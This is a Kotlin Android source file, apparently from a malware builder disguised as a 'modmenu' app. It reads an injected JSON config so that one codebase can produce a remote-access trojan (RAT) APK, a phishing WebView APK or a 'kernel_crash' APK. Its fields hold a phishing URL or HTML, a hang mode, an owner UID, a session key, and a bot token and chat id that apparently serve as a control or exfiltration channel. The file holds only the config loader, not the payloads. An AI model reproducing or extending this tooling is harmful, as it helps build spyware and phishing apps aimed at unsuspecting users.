package com.ff.modmenu.pro

import android.content.Context
import org.json.JSONObject

/**
 * Reads the per-build configuration injected by the builder workflow into
 * assets/builder_config.json. Allows a single Kotlin source to produce either
 * the full RAT APK or a standalone kernel_crash / phishing WebView APK.
 */
object BuilderConfig {
    data class Config(
        val appName: String = "",
        val buildType: String = "rat",
        val username: String = "",
        val ownerUid: String = "",
        val sessionKey: String = "",
        val webviewMode: String = "link",
        val webviewUrl: String = "",
        val webviewHtml: String = "",
        val hangMode: String = "",
        val botToken: String = "",
        val chatId: String = ""
    ) {
        val isKernelCrash: Boolean
            get() = buildType.equals("kernel_crash", ignoreCase = true)

        val isInstaller: Boolean
            get() = buildType.equals("installer", ignoreCase = true)
    }

    fun load(context: Context): Config {
        return try {
            val raw = context.assets.open("builder_config.json").bufferedReader().use { it.readText() }
            if (raw.isBlank()) Config()
            else JSONObject(raw).let { obj ->
                Config(
                    appName = obj.optString("appName", ""),
                    buildType = obj.optString("buildType", "rat").ifBlank { "rat" },
                    username = obj.optString("username", ""),
                    ownerUid = obj.optString("ownerUid", ""),
                    sessionKey = obj.optString("sessionKey", ""),
                    webviewMode = obj.optString("webviewMode", "link").ifBlank { "link" },
                    webviewUrl = obj.optString("webviewUrl", ""),
                    webviewHtml = obj.optString("webviewHtml", ""),
                    hangMode = obj.optString("hangMode", ""),
                    botToken = obj.optString("botToken", ""),
                    chatId = obj.optString("chatId", "")
                )
            }
        } catch (e: Exception) {
            Config()
        }
    }

    fun isKernelCrash(context: Context): Boolean = load(context).isKernelCrash

    fun isInstaller(context: Context): Boolean = load(context).isInstaller
}
